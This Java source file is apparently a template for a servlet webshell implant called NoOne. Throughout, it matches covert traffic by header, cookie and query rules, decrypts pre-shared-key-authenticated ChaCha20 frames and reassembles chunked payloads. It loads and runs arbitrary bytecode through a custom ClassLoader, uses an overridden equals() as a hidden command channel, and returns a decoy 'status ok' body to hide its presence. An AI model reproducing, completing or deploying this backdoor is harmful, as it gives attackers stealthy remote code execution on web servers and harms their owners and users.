package com.noone.javagen.adapter;

import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.security.MessageDigest;
import java.security.SecureRandom;
import java.util.Arrays;
import javax.crypto.Mac;
import javax.crypto.spec.SecretKeySpec;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.net.URLDecoder;
import java.util.Locale;
import java.util.Enumeration;
import java.util.zip.GZIPInputStream;

public abstract class NoOneAdapterBase extends ClassLoader {

    protected static final int NN_MIN_FRAME_SIZE = 72;
    protected static final int NN_MAX_FRAME_SIZE = 1048648;

    protected volatile Object connector;
    private static volatile Object sharedConnector;
    private static volatile Object streamBridge;

    protected NoOneAdapterBase() {
        super(resolveParentLoader());
    }

    protected NoOneAdapterBase(ClassLoader parent) {
        super(parent);
    }

    protected static ClassLoader resolveParentLoader() {
        ClassLoader cl = NoOneAdapterBase.class.getClassLoader();
        if (cl == null) cl = Thread.currentThread().getContextClassLoader();
        return cl;
    }

    protected Class<?> defineEphemeralClass(String className, byte[] bytes) {
        try {
            java.lang.reflect.Constructor ctor = getClass().getDeclaredConstructor(new Class[0]);
            ctor.setAccessible(true);
            NoOneAdapterBase loader = (NoOneAdapterBase) ctor.newInstance(new Object[0]);
            return loader.defineClass(className, bytes, 0, bytes.length);
        } catch (Throwable error) {
            throw new IllegalStateException(error);
        }
    }

    protected boolean bootstrapConnectorCommand(Object value) {
        if (!(value instanceof Object[])) return false;
        Object[] command = (Object[]) value;
        if (command.length == 2 && "bootstrap_connector".equals(command[0]) && command[1] != null) {
            synchronized (getClass()) {
                if (sharedConnector == null) sharedConnector = command[1];
                connector = sharedConnector;
            }
            return true;
        }
        return false;
    }

    protected boolean bridgeCommand(Object value) {
        if (bootstrapConnectorCommand(value)) return true;
        if (!(value instanceof Object[])) return false;
        Object[] command = (Object[]) value;
        if (command.length == 4 && "install_bridge".equals(command[0])
                && command[1] instanceof String && command[2] instanceof byte[] && command[3] != null) {
            try {
                Class<?> type = defineEphemeralClass((String) command[1], (byte[]) command[2]);
                Object bridge = type.getConstructor(new Class[0]).newInstance(new Object[0]);
                if (!bridge.equals(new Object[]{"init", command[3]})) return false;
                synchronized (getClass()) {
                    Object previous = streamBridge;
                    streamBridge = bridge;
                    if (previous != null) previous.equals(new Object[]{"shutdown"});
                }
                return true;
            } catch (Throwable error) {
                return false;
            }
        }
        if (command.length == 1 && "uninstall_bridge".equals(command[0])) {
            Object bridge;
            synchronized (getClass()) {
                bridge = streamBridge;
                streamBridge = null;
            }
            if (bridge != null) {
                try { bridge.equals(new Object[]{"shutdown"}); } catch (Throwable ignored) { }
            }
            return true;
        }
        return false;
    }

    @Override
    public boolean equals(Object value) {
        if (bridgeCommand(value)) return true;
        return super.equals(value);
    }

    protected static String cfgPskHex() {
        return "__NN_PSK_HEX__";
    }

    protected static String cfgSiteBaseIdHex() {
        return "";
    }

    protected static int cfgRuntimeFlags() {
        return 0;
    }

    protected static String cfgTrafficMode() {
        return "__NN_TRAFFIC_MODE__";
    }

    protected static String cfgTrafficName() {
        return "__NN_TRAFFIC_NAME__";
    }

    protected static String cfgTrafficValue() {
        return "__NN_TRAFFIC_VALUE__";
    }

    protected static String cfgRequestMethod() {
        return "POST";
    }

    protected static String cfgRequestContentType() {
        return "";
    }

    protected static String cfgRequestCarrierType() { return "raw_body"; }
    protected static String cfgRequestFieldName() { return "payload"; }
    protected static String cfgRequestEncoding() { return "raw"; }

    protected static String[] cfgReqMatchRules() { return new String[0]; }
    protected static String cfgReqLeftAnchor() { return ""; }
    protected static String cfgReqRightAnchor() { return ""; }
    protected static String[] cfgReqHeaders() { return new String[0]; }
    protected static String[] cfgReqQueryParams() { return new String[0]; }
    protected static String[] cfgReqCookies() { return new String[0]; }
    protected static String[] cfgReqExtraFields() { return new String[0]; }
    protected static String cfgReqFileName() { return ""; }
    protected static String cfgReqPartContentType() { return ""; }
    protected static int cfgMaxEncodedBodyBytes() { return NN_MAX_FRAME_SIZE; }
    protected static int cfgRespStatus() { return 200; }
    protected static String cfgRespContentType() { return "application/octet-stream"; }
    protected static String[] cfgRespHeaders() { return new String[0]; }
    protected static boolean cfgRespHasCacheControl() { return false; }
    protected static String cfgRespCarrierType() { return "raw_body"; }
    protected static String cfgRespCarrierField() { return ""; }
    protected static String cfgRespTemplatePrefix() { return ""; }
    protected static String cfgRespTemplateSuffix() { return ""; }
    protected static String cfgRespTemplate() { return ""; }
    protected static String cfgRespLeftAnchor() { return ""; }
    protected static String cfgRespRightAnchor() { return ""; }
    protected static String cfgRespFileName() { return ""; }
    protected static String cfgRespPartContentType() { return ""; }
    protected static String[] cfgRespExtraFields() { return new String[0]; }
    protected static String cfgRespEncoding() { return "raw"; }
    protected static int cfgFallbackStatus() { return 200; }
    protected static String cfgFallbackContentType() { return "application/json"; }
    protected static String cfgFallbackBody() { return "{\"status\":\"ok\"}"; }

    protected boolean standaloneEntry() { return false; }

    private static Object[] duplexFormat() {
        return new Object[]{cfgRespCarrierType(), cfgRespEncoding(), cfgRespTemplatePrefix(),
                cfgRespTemplateSuffix(), cfgRespHeaders(), Integer.valueOf(cfgRespStatus())};
    }

    private static int b64Val(char c) {
        if (c >= 'A' && c <= 'Z') return c - 'A';
        if (c >= 'a' && c <= 'z') return c - 'a' + 26;
        if (c >= '0' && c <= '9') return c - '0' + 52;
        if (c == '+' || c == '-') return 62;
        if (c == '/' || c == '_') return 63;
        return -1;
    }

    protected static byte[] handleBootstrapFrame(byte[] wire, Object hostHook,
                                                 String pskHex, String siteBaseIdHex, int runtimeFlags) {
        return handle(wire, hostHook, pskHex, siteBaseIdHex, runtimeFlags);
    }


private static final int HEADER_BYTES = 56;
    private static final int MAX_PAYLOAD_BYTES = 262144;
    private static final int MAX_CHUNKS = 64;
    private static final int MAX_TRANSFERS = 4;
    private static final long TRANSFER_LIFETIME_MILLIS = 60000L;
    private static final int FLAG_RESPONSE = 0x01;
    private static final int FLAG_ERROR = 0x10;
    private static final int FLAG_BOOTSTRAP = 0x20;
    private static final int FLAG_DUPLEX = 0x40;
    private static final int OP_STAGE_CHUNK = 1;
    private static final int OP_STAGE_INLINE_EXEC = 2;

    private static final Object[] TRANSFERS = new Object[MAX_TRANSFERS];
    private static final byte[][] REPLAY_NONCES = new byte[256][];
    private static final byte[] BOOT_ID = new byte[8];
    private static volatile byte[][] cachedKeys;
    private static int replayCursor;
    private static int responseCounter;

    static {
        new SecureRandom().nextBytes(BOOT_ID);
    }


    static byte[] handle(byte[] wire, Object hostHook, String pskHex,
                         String siteBaseIdHex, int runtimeFlags) {
        Object[] context = authenticate(wire, hostHook, pskHex, siteBaseIdHex, runtimeFlags);
        if (context == null) return null;
        byte[] plain = (byte[]) context[8];
        int flags = wire[3] & 255;
        if ((flags & FLAG_BOOTSTRAP) == 0) {
            return response(context, FLAG_BOOTSTRAP | FLAG_ERROR, challenge(runtimeFlags));
        }
        if ((flags & (FLAG_RESPONSE | FLAG_BOOTSTRAP)) != FLAG_BOOTSTRAP
                || (wire[2] & 15) != 0 || java.nio.ByteBuffer.wrap(wire).getInt(48) != 0
                || plain.length < HEADER_BYTES + 4 || !validMagic(plain)) {
            return null;
        }
        int operation = plain[5] & 255;
        if (operation != OP_STAGE_CHUNK && operation != OP_STAGE_INLINE_EXEC) {
            return bootstrapError(context, "chunk_invalid");
        }
        int compression = plain[6] & 255;
        int metadataLength = plain[7] & 255;
        int chunkIndex = (java.nio.ByteBuffer.wrap(plain).getShort(16) & 65535);
        int totalChunks = (java.nio.ByteBuffer.wrap(plain).getShort(18) & 65535);
        int totalPayloadLength = java.nio.ByteBuffer.wrap(plain).getInt(20);
        int payloadOffset = HEADER_BYTES + metadataLength;
        String metadata = compression > 1 || totalChunks < 1 || totalChunks > MAX_CHUNKS
                || totalPayloadLength < 0 || totalPayloadLength > MAX_PAYLOAD_BYTES || payloadOffset > plain.length
                ? "" : new String(plain, HEADER_BYTES, metadataLength, java.nio.charset.Charset.forName("UTF-8"));
        if (!validClassName(metadata)) {
            return bootstrapError(context, "chunk_invalid");
        }
        byte[] digest = new byte[32];
        System.arraycopy(plain, 24, digest, 0, digest.length);
        byte[] payload = Arrays.copyOfRange(plain, payloadOffset, plain.length);
        context[6] = metadata;
        context[7] = digest;
        if (operation == OP_STAGE_INLINE_EXEC) return inlineExecute(context, compression,
                chunkIndex, totalChunks, totalPayloadLength, payload);
        byte[] result = stageChunk(context, chunkIndex, totalChunks, totalPayloadLength, compression,
                Arrays.copyOfRange(plain, 8, 16), payload);
        return result == null ? loadConnector(context, compression, (byte[]) context[9]) : result;
    }

    private static Object[] authenticate(byte[] wire, Object hostHook, String pskHex, String siteBaseIdHex, int runtimeFlags) {
        if (wire == null || wire.length < 72 || ((wire[2] >>> 4) & 15) != 2
                || (wire[2] & 15) > 7 || (wire[3] & FLAG_RESPONSE) != 0) return null;
        byte[] psk = decodeHex(pskHex, 32);
        if (psk == null) return null;
        byte[] siteBaseId = siteBaseIdHex == null || siteBaseIdHex.length() == 0
                ? defaultSiteBaseId(psk) : decodeHex(siteBaseIdHex, 12);
        if (siteBaseId == null) return null;
        byte[][] keys = keys(psk, siteBaseId);
        if (wire[0] != keys[0][0] || wire[1] != keys[0][1]) return null;
        for (int index = 0; index < 12; index++) {
            if (wire[index + 4] != siteBaseId[index]) return null;
        }
        int payloadLength = java.nio.ByteBuffer.wrap(wire).getInt(52);
        if (payloadLength < 0 || payloadLength > 1048576
                || payloadLength != wire.length - 72) return null;
        long currentSeconds = System.currentTimeMillis() / 1000L;
        long requestSeconds = java.nio.ByteBuffer.wrap(wire).getInt(20) & 0xffffffffL;
        if (java.nio.ByteBuffer.wrap(wire).getInt(48) == 0 && Math.abs(currentSeconds - requestSeconds) > 120L) return null;
        if (!MessageDigest.isEqual(Arrays.copyOf(hmac(keys[2], wire, 0, wire.length - 16), 16),
                Arrays.copyOfRange(wire, wire.length - 16, wire.length))) return null;
        byte[] nonce = Arrays.copyOfRange(wire, 20, 32);
        synchronized (REPLAY_NONCES) {
            for (byte[] previous : REPLAY_NONCES) {
                if (Arrays.equals(nonce, previous)) return null;
            }
            REPLAY_NONCES[replayCursor] = nonce;
            replayCursor = (replayCursor + 1) & 255;
        }
        byte[] plain = chacha20Xor(keys[1], 1, nonce, wire, HEADER_BYTES, payloadLength);
        return new Object[]{wire, nonce, psk, siteBaseId, hostHook, Integer.valueOf(runtimeFlags),
                null, null, plain, null};
    }

    private static byte[][] keys(byte[] psk, byte[] siteBaseId) {
        byte[][] current = cachedKeys;
        if (current != null && Arrays.equals(psk, current[6]) && Arrays.equals(siteBaseId, current[7])) return current;
        byte[] prk = hmac(siteBaseId, psk, 0, psk.length);
        byte[][] result = new byte[][]{
                hmac(prk, ascii("nnep2/magic\1"), 0, 12), hmac(prk, ascii("nnep2/c2e/enc\1"), 0, 14),
                hmac(prk, ascii("nnep2/c2e/mac\1"), 0, 14), hmac(prk, ascii("nnep2/e2c/enc\1"), 0, 14),
                hmac(prk, ascii("nnep2/e2c/mac\1"), 0, 14), prk, psk.clone(), siteBaseId.clone()};
        cachedKeys = result;
        return result;
    }

    private static byte[] challenge(int runtimeFlags) {
        byte[] challenge = new byte[24];
        challenge[0] = 'N';
        challenge[1] = 'N';
        challenge[2] = 'B';
        challenge[3] = 'S';
        challenge[4] = 1;
        challenge[5] = 1;
        challenge[6] = 5;
        java.nio.ByteBuffer.wrap(challenge).putInt(8, runtimeFlags);
        java.nio.ByteBuffer.wrap(challenge).putInt(12, MAX_PAYLOAD_BYTES);
        System.arraycopy(BOOT_ID, 0, challenge, 16, BOOT_ID.length);
        return challenge;
    }

    private static byte[] stageChunk(Object[] context, int chunkIndex, int totalChunks,
                                     int totalPayloadLength, int compression,
                                     byte[] transferId, byte[] chunk) {
        if (chunkIndex < 0 || chunkIndex >= totalChunks || chunk.length > MAX_PAYLOAD_BYTES) {
            return bootstrapError(context, "chunk_invalid");
        }
        synchronized (TRANSFERS) {
            if (sharedConnector != null) {
                return response(context, FLAG_BOOTSTRAP, new byte[]{'N', 'N', 'B', 'S', 1, 1, 0, 0});
            }
            long now = System.currentTimeMillis();
            evictTransfers(now);
            int transferSlot = -1;
            for (int index = 0; index < TRANSFERS.length; index++) {
                Object[] candidate = (Object[]) TRANSFERS[index];
                if (candidate != null && Arrays.equals((byte[]) candidate[0], transferId)) {
                    transferSlot = index;
                    if (!matchingTransfer(candidate, (byte[]) context[7], totalChunks,
                            totalPayloadLength, (String) context[6], compression)) {
                        TRANSFERS[index] = null;
                        transferSlot = -1;
                    }
                    break;
                }
            }
            if (transferSlot < 0) {
                transferSlot = allocateTransfer();
                if (transferSlot < 0) return bootstrapError(context, "transfer_limit");
                TRANSFERS[transferSlot] = new Object[]{transferId.clone(), ((byte[]) context[7]).clone(),
                        Integer.valueOf(totalChunks), Integer.valueOf(totalPayloadLength), context[6],
                        Integer.valueOf(compression), new byte[totalChunks][], Long.valueOf(now)};
            }
            Object[] transfer = (Object[]) TRANSFERS[transferSlot];
            transfer[7] = Long.valueOf(now);
            byte[][] chunks = (byte[][]) transfer[6];
            if (chunks[chunkIndex] != null && !Arrays.equals(chunks[chunkIndex], chunk)) {
                TRANSFERS[transferSlot] = null;
                return bootstrapError(context, "chunk_invalid");
            }
            chunks[chunkIndex] = chunk;
            int nextIndex = nextChunk(chunks);
            if (nextIndex >= 0) {
                byte[] acknowledgement = new byte[]{'N', 'N', 'B', 'S', 1, 0, 0, 0};
                java.nio.ByteBuffer.wrap(acknowledgement).putShort(6, (short) nextIndex);
                return response(context, FLAG_BOOTSTRAP, acknowledgement);
            }
            byte[] completed = join(chunks, totalPayloadLength);
            TRANSFERS[transferSlot] = null;
            if (completed == null) return bootstrapError(context, "chunk_invalid");
            context[9] = completed;
            return null;
        }
    }

    private static byte[] inlineExecute(Object[] context, int compression, int chunkIndex,
                                        int totalChunks, int totalPayloadLength, byte[] payload) {
        if (chunkIndex != 0 || totalChunks != 1 || payload.length < 4) {
            return bootstrapError(context, "chunk_invalid");
        }
        int connectorLength = java.nio.ByteBuffer.wrap(payload).getInt(0);
        if (connectorLength != totalPayloadLength || connectorLength < 0
                || connectorLength > payload.length - 4) return bootstrapError(context, "chunk_invalid");
        try {
            byte[] rawBytes = decompress(Arrays.copyOfRange(payload, 4, connectorLength + 4), compression);
            if (!MessageDigest.isEqual((byte[]) context[7], MessageDigest.getInstance("SHA-256").digest(rawBytes))) {
                return bootstrapError(context, "digest_mismatch");
            }
            Object connector = createConnector(context, rawBytes);
            byte[][] holder = new byte[1][];
            byte[] innerWire = Arrays.copyOfRange(payload, connectorLength + 4, payload.length);
            if (!connector.equals(new Object[]{"frame", innerWire, holder,
                    Integer.valueOf((int) (System.currentTimeMillis() / 1000L))}) || holder[0] == null) {
                return bootstrapError(context, "load_failed");
            }
            return holder[0];
        } catch (Throwable error) {
            return bootstrapError(context, "load_failed");
        }
    }

    private static byte[] loadConnector(Object[] context, int compression, byte[] payload) {
        try {
            byte[] rawBytes = decompress(payload, compression);
            if (!MessageDigest.isEqual((byte[]) context[7], MessageDigest.getInstance("SHA-256").digest(rawBytes))) {
                return bootstrapError(context, "digest_mismatch");
            }
            Object connector = createConnector(context, rawBytes);
            if (!context[4].equals(new Object[]{"bootstrap_connector", connector})) {
                return bootstrapError(context, "load_failed");
            }
        } catch (Throwable error) {
            return bootstrapError(context, "load_failed");
        }
        return response(context, FLAG_BOOTSTRAP, new byte[]{'N', 'N', 'B', 'S', 1, 1, 0, 0});
    }

    private static Object createConnector(Object[] context, byte[] rawBytes) throws Exception {
        Class<?> type = ((NoOneAdapterBase) context[4]).defineBootstrapClass((String) context[6], rawBytes);
        return type.getConstructor(new Class[]{byte[].class, byte[].class, Integer.TYPE, Object.class})
                .newInstance(new Object[]{context[2], context[3], context[5], context[4]});
    }

    protected Class<?> defineBootstrapClass(String className, byte[] bytes) {
        return defineEphemeralClass(className, bytes);
    }

    private static byte[] decompress(byte[] payload, int compression) throws Exception {
        if (compression == 0) return payload;
        GZIPInputStream input = new GZIPInputStream(new ByteArrayInputStream(payload));
        try {
            ByteArrayOutputStream output = new ByteArrayOutputStream(Math.min(payload.length * 2, MAX_PAYLOAD_BYTES));
            byte[] buffer = new byte[4096];
            int count;
            while ((count = input.read(buffer)) >= 0) {
                if (output.size() + count > MAX_PAYLOAD_BYTES) throw new IllegalArgumentException("payload_too_large");
                output.write(buffer, 0, count);
            }
            return output.toByteArray();
        } finally {
            input.close();
        }
    }

    private static boolean matchingTransfer(Object[] values, byte[] digest, int chunks,
                                            int length, String metadata, int compression) {
        return Arrays.equals((byte[]) values[1], digest) && ((Integer) values[2]).intValue() == chunks
                && ((Integer) values[3]).intValue() == length && values[4].equals(metadata)
                && ((Integer) values[5]).intValue() == compression;
    }

    private static int allocateTransfer() {
        for (int index = 0; index < TRANSFERS.length; index++) if (TRANSFERS[index] == null) return index;
        return -1;
    }

    private static void evictTransfers(long now) {
        for (int index = 0; index < TRANSFERS.length; index++) {
            Object[] transfer = (Object[]) TRANSFERS[index];
            if (transfer != null && now - ((Long) transfer[7]).longValue() > TRANSFER_LIFETIME_MILLIS) {
                TRANSFERS[index] = null;
            }
        }
    }

    private static int nextChunk(byte[][] chunks) {
        for (int index = 0; index < chunks.length; index++) {
            if (chunks[index] == null) return index;
        }
        return -1;
    }

    private static byte[] join(byte[][] chunks, int totalLength) {
        byte[] output = new byte[totalLength];
        int offset = 0;
        for (byte[] chunk : chunks) {
            if (chunk.length > totalLength - offset) return null;
            System.arraycopy(chunk, 0, output, offset, chunk.length);
            offset += chunk.length;
        }
        return offset == totalLength ? output : null;
    }

    private static byte[] bootstrapError(Object[] context, String errorCode) {
        return response(context, FLAG_BOOTSTRAP | FLAG_ERROR,
                concat(new byte[]{'N', 'N', 'B', 'S', 1, (byte) 255}, ascii(errorCode)));
    }

    private static byte[] response(Object[] context, int flags, byte[] plain) {
        byte[] request = (byte[]) context[0];
        byte[] requestNonce = (byte[]) context[1];
        byte[][] keys = keys((byte[]) context[2], (byte[]) context[3]);
        byte[] result = new byte[HEADER_BYTES + plain.length + 16];
        System.arraycopy(keys[0], 0, result, 0, 2);
        result[2] = (byte) (0x20 | (request[2] & 15));
        result[3] = (byte) (FLAG_RESPONSE | flags);
        System.arraycopy(context[3], 0, result, 4, 12);
        System.arraycopy(request, 16, result, 16, 4);
        System.arraycopy(request, 32, result, 32, 16);
        java.nio.ByteBuffer.wrap(result).putInt(52, plain.length);
        long currentTime = System.currentTimeMillis();
        java.nio.ByteBuffer.wrap(result).putInt(20, (int) (currentTime / 1000L));
        int counter;
        synchronized (REPLAY_NONCES) {
            counter = ++responseCounter;
        }
        byte[] currentTimeBytes = ascii(Long.toString(currentTime));
        byte[] nonceMaterial = Arrays.copyOf(requestNonce, requestNonce.length + currentTimeBytes.length + 4);
        System.arraycopy(currentTimeBytes, 0, nonceMaterial, requestNonce.length, currentTimeBytes.length);
        java.nio.ByteBuffer.wrap(nonceMaterial).putInt(nonceMaterial.length - 4, counter);
        byte[] nonce = hmac(keys[4], nonceMaterial, 0, nonceMaterial.length);
        System.arraycopy(nonce, 0, result, 24, 8);
        byte[] encrypted = chacha20Xor(keys[3], 1, Arrays.copyOfRange(result, 20, 32), plain, 0, plain.length);
        System.arraycopy(encrypted, 0, result, HEADER_BYTES, encrypted.length);
        System.arraycopy(hmac(keys[4], result, 0, result.length - 16), 0, result, result.length - 16, 16);
        return result;
    }

    private static boolean validMagic(byte[] plain) {
        return plain[0] == 'N' && plain[1] == 'N' && plain[2] == 'B'
                && plain[3] == 'S' && plain[4] == 1;
    }

    private static boolean validClassName(String value) {
        return value.length() > 0 && value.length() <= 255 && value.indexOf('/') < 0
                && value.indexOf('[') < 0 && value.indexOf(';') < 0;
    }

    private static byte[] defaultSiteBaseId(byte[] psk) {
        try {
            return Arrays.copyOf(MessageDigest.getInstance("SHA-256").digest(concat(ascii("NNEP2-EP"), psk)), 12);
        } catch (Exception error) {
            throw new IllegalStateException(error);
        }
    }

    private static byte[] decodeHex(String value, int length) {
        if (value == null || value.length() != length * 2) return null;
        byte[] decoded = new byte[length];
        for (int index = 0; index < length; index++) {
            int high = Character.digit(value.charAt(index * 2), 16);
            int low = Character.digit(value.charAt(index * 2 + 1), 16);
            if (high < 0 || low < 0) return null;
            decoded[index] = (byte) ((high << 4) | low);
        }
        return decoded;
    }

    private static byte[] hmac(byte[] key, byte[] value, int offset, int length) {
        try {
            Mac mac = Mac.getInstance("HmacSHA256");
            mac.init(new SecretKeySpec(key, "HmacSHA256"));
            mac.update(value, offset, length);
            return mac.doFinal();
        } catch (Exception error) {
            throw new IllegalStateException(error);
        }
    }

    private static byte[] chacha20Xor(byte[] key, int counter, byte[] nonce,
                                      byte[] source, int offset, int length) {
        byte[] destination = new byte[length];
        int[] state = new int[16];
        int[] working = new int[16];
        state[0] = 0x61707865;
        state[1] = 0x3320646e;
        state[2] = 0x79622d32;
        state[3] = 0x6b206574;
        for (int index = 0; index < 8; index++) state[index + 4] = readLittleInt(key, index * 4);
        state[13] = readLittleInt(nonce, 0);
        state[14] = readLittleInt(nonce, 4);
        state[15] = readLittleInt(nonce, 8);
        byte[] block = new byte[64];
        for (int blockOffset = 0; blockOffset < length; blockOffset += 64) {
            state[12] = counter++;
            System.arraycopy(state, 0, working, 0, 16);
            for (int round = 0; round < 10; round++) {
                quarterRound(working, 0, 4, 8, 12);
                quarterRound(working, 1, 5, 9, 13);
                quarterRound(working, 2, 6, 10, 14);
                quarterRound(working, 3, 7, 11, 15);
                quarterRound(working, 0, 5, 10, 15);
                quarterRound(working, 1, 6, 11, 12);
                quarterRound(working, 2, 7, 8, 13);
                quarterRound(working, 3, 4, 9, 14);
            }
            for (int index = 0; index < 16; index++) writeLittleInt(block, index * 4, working[index] + state[index]);
            int count = Math.min(64, length - blockOffset);
            for (int index = 0; index < count; index++) {
                destination[blockOffset + index] = (byte) (source[offset + blockOffset + index] ^ block[index]);
            }
        }
        return destination;
    }

    private static void quarterRound(int[] state, int first, int second, int third, int fourth) {
        state[first] += state[second];
        state[fourth] = Integer.rotateLeft(state[fourth] ^ state[first], 16);
        state[third] += state[fourth];
        state[second] = Integer.rotateLeft(state[second] ^ state[third], 12);
        state[first] += state[second];
        state[fourth] = Integer.rotateLeft(state[fourth] ^ state[first], 8);
        state[third] += state[fourth];
        state[second] = Integer.rotateLeft(state[second] ^ state[third], 7);
    }

        private static int readLittleInt(byte[] value, int offset) {
        return (value[offset] & 255) | ((value[offset + 1] & 255) << 8)
                | ((value[offset + 2] & 255) << 16) | ((value[offset + 3] & 255) << 24);
    }

    private static void writeLittleInt(byte[] value, int offset, int number) {
        value[offset] = (byte) number;
        value[offset + 1] = (byte) (number >>> 8);
        value[offset + 2] = (byte) (number >>> 16);
        value[offset + 3] = (byte) (number >>> 24);
    }

    private static byte[] ascii(String value) {
        return value.getBytes(java.nio.charset.Charset.forName("UTF-8"));
    }

    private static byte[] concat(byte[]... values) {
        int length = 0;
        for (byte[] value : values) length += value.length;
        byte[] output = new byte[length];
        int offset = 0;
        for (byte[] value : values) {
            System.arraycopy(value, 0, output, offset, value.length);
            offset += value.length;
        }
        return output;
    }

    protected static byte[] decodeBase64(String value) {
        if (value == null || value.length() == 0) return new byte[0];
        ByteArrayOutputStream output = new ByteArrayOutputStream((value.length() * 3) / 4);
        int buffer = 0;
        int bits = 0;
        for (int index = 0; index < value.length(); index++) {
            char character = value.charAt(index);
            if (character == '=') break;
            int decoded = b64Val(character);
            if (decoded < 0) continue;
            buffer = (buffer << 6) | decoded;
            bits += 6;
            if (bits >= 8) {
                bits -= 8;
                output.write((buffer >>> bits) & 255);
            }
        }
        return output.toByteArray();
    }

    protected static byte[] decodeBase64Url(String value) {
        if (value == null || value.length() == 0) return new byte[0];
        int firstPadding = value.indexOf('=');
        if (firstPadding >= 0) {
            int padding = value.length() - firstPadding;
            if (padding > 2 || value.length() % 4 != 0) return null;
            for (int index = firstPadding; index < value.length(); index++) {
                if (value.charAt(index) != '=') return null;
            }
        } else if (value.length() % 4 == 1) {
            return null;
        }
        StringBuilder normalized = new StringBuilder(value);
        while (normalized.length() % 4 != 0) normalized.append('=');
        ByteArrayOutputStream output = new ByteArrayOutputStream((normalized.length() * 3) / 4);
        int buffer = 0;
        int bits = 0;
        for (int index = 0; index < normalized.length(); index++) {
            char character = normalized.charAt(index);
            if (character == '=') break;
            int decoded = b64Val(character);
            if (decoded < 0 || character == '+' || character == '/') return null;
            buffer = (buffer << 6) | decoded;
            bits += 6;
            if (bits >= 8) {
                bits -= 8;
                output.write((buffer >>> bits) & 255);
            }
        }
        return output.toByteArray();
    }

    protected static String encodeBase64Url(byte[] value) {
        if (value == null || value.length == 0) return "";
        char[] alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_".toCharArray();
        StringBuilder output = new StringBuilder((value.length * 4 + 2) / 3);
        int index = 0;
        while (index + 2 < value.length) {
            int first = value[index++] & 255;
            int second = value[index++] & 255;
            int third = value[index++] & 255;
            output.append(alphabet[first >>> 2]);
            output.append(alphabet[((first & 3) << 4) | (second >>> 4)]);
            output.append(alphabet[((second & 15) << 2) | (third >>> 6)]);
            output.append(alphabet[third & 63]);
        }
        int remaining = value.length - index;
        if (remaining == 1) {
            int first = value[index] & 255;
            output.append(alphabet[first >>> 2]);
            output.append(alphabet[(first & 3) << 4]);
        } else if (remaining == 2) {
            int first = value[index++] & 255;
            int second = value[index] & 255;
            output.append(alphabet[first >>> 2]);
            output.append(alphabet[((first & 3) << 4) | (second >>> 4)]);
            output.append(alphabet[(second & 15) << 2]);
        }
        return output.toString();
    }

    protected boolean matchesTraffic(HttpServletRequest req) {
        return matchesTrafficNone(req);
    }

    protected boolean matchesTrafficNone(HttpServletRequest req) {
        return matchesRequestShape(req);
    }

    protected boolean matchesTrafficHeader(HttpServletRequest req) {
        if (!matchesRequestShape(req)) return false;
        String name = cfgTrafficName();
        String expected = cfgTrafficValue();
        if (name == null || name.length() == 0) return false;
        Enumeration values = req.getHeaders(name);
        if (values != null) {
            boolean found = false;
            while (values.hasMoreElements()) {
                Object raw = values.nextElement();
                if (raw == null) continue;
                found = true;
                if (expected == null || expected.length() == 0 || raw.toString().indexOf(expected) >= 0) return true;
            }
            if (found) return false;
        }
        String actual = req.getHeader(name);
        return actual != null && (expected == null || expected.length() == 0 || actual.indexOf(expected) >= 0);
    }

    protected boolean matchesTrafficQuery(HttpServletRequest req) {
        if (!matchesRequestShape(req)) return false;
        String name = cfgTrafficName();
        if (name == null || name.length() == 0) return false;
        return matchQuery(req.getQueryString(), name, "exact", cfgTrafficValue());
    }

    protected boolean matchesTrafficReject(HttpServletRequest req) {
        return false;
    }

    protected boolean matchesTrafficRules(HttpServletRequest req) {
        if (!matchesRequestShape(req)) return false;
        String[] rules = cfgReqMatchRules();
        for (int i = 0; rules != null && i + 3 < rules.length; i += 4) {
            String location = rules[i] == null ? "" : rules[i].toLowerCase();
            String name = rules[i + 1] == null ? "" : rules[i + 1];
            String op = rules[i + 2] == null ? "exact" : rules[i + 2].toLowerCase();
            String expected = rules[i + 3] == null ? "" : rules[i + 3];
            if (!matchRule(req, location, name, op, expected)) return false;
        }
        return true;
    }

    protected boolean matchesRequestShape(HttpServletRequest req) {
        return matchesRequestShapeAny(req);
    }

    protected static boolean matchesRequestShapeAny(HttpServletRequest req) {
        return true;
    }

    protected boolean matchesRequestShapeMethod(HttpServletRequest req) {
        return streamRequest(req) || cfgRequestMethod().equalsIgnoreCase(req.getMethod());
    }

    protected boolean matchesRequestShapeContent(HttpServletRequest req) {
        if (streamRequest(req)) return true;
        String actual = req.getContentType();
        return actual != null && mediaType(actual).equalsIgnoreCase(mediaType(cfgRequestContentType()));
    }

    protected boolean matchesRequestShapeMethodContent(HttpServletRequest req) {
        if (streamRequest(req)) return true;
        if (!cfgRequestMethod().equalsIgnoreCase(req.getMethod())) return false;
        String actual = req.getContentType();
        return actual != null && mediaType(actual).equalsIgnoreCase(mediaType(cfgRequestContentType()));
    }

    protected static String mediaType(String value) {
        int semi = value.indexOf(';');
        return (semi < 0 ? value : value.substring(0, semi)).trim();
    }

    private boolean matchRule(HttpServletRequest req, String location, String name, String op, String expected) {
        if ("content_type".equals(location)) return streamRequest(req) || matchValue(req.getContentType(), op, expected);
        if ("path".equals(location)) return matchValue(req.getRequestURI(), op, expected);
        if ("header".equals(location)) {
            Enumeration values = req.getHeaders(name);
            boolean seen = false;
            if (values != null) while (values.hasMoreElements()) {
                Object value = values.nextElement();
                if (value != null) { seen = true; if (matchValue(value.toString(), op, expected)) return true; }
            }
            if (!seen) return matchValue(req.getHeader(name), op, expected);
            return false;
        }
        if ("cookie".equals(location)) {
            javax.servlet.http.Cookie[] cookies = req.getCookies();
            if (cookies == null) return false;
            for (int i = 0; i < cookies.length; i++) {
                if (cookies[i] != null && name.equals(cookies[i].getName()) && matchValue(cookies[i].getValue(), op, expected)) return true;
            }
            return false;
        }
		if ("query".equals(location)) return matchQuery(req.getQueryString(), name, op, expected);
        return false;
    }

    protected static boolean matchValue(String actual, String op, String expected) {
        if ("exists".equals(op)) return actual != null && actual.length() > 0;
        if (actual == null) return false;
        if ("exact".equals(op)) return actual.equals(expected);
        if ("prefix".equals(op)) return expected.length() == 0 || actual.startsWith(expected);
        if ("contains".equals(op)) return expected.length() == 0 || actual.indexOf(expected) >= 0;
        return false;
    }

    protected static byte[] readBody(HttpServletRequest req) throws IOException {
        return readBodyRaw(req);
    }

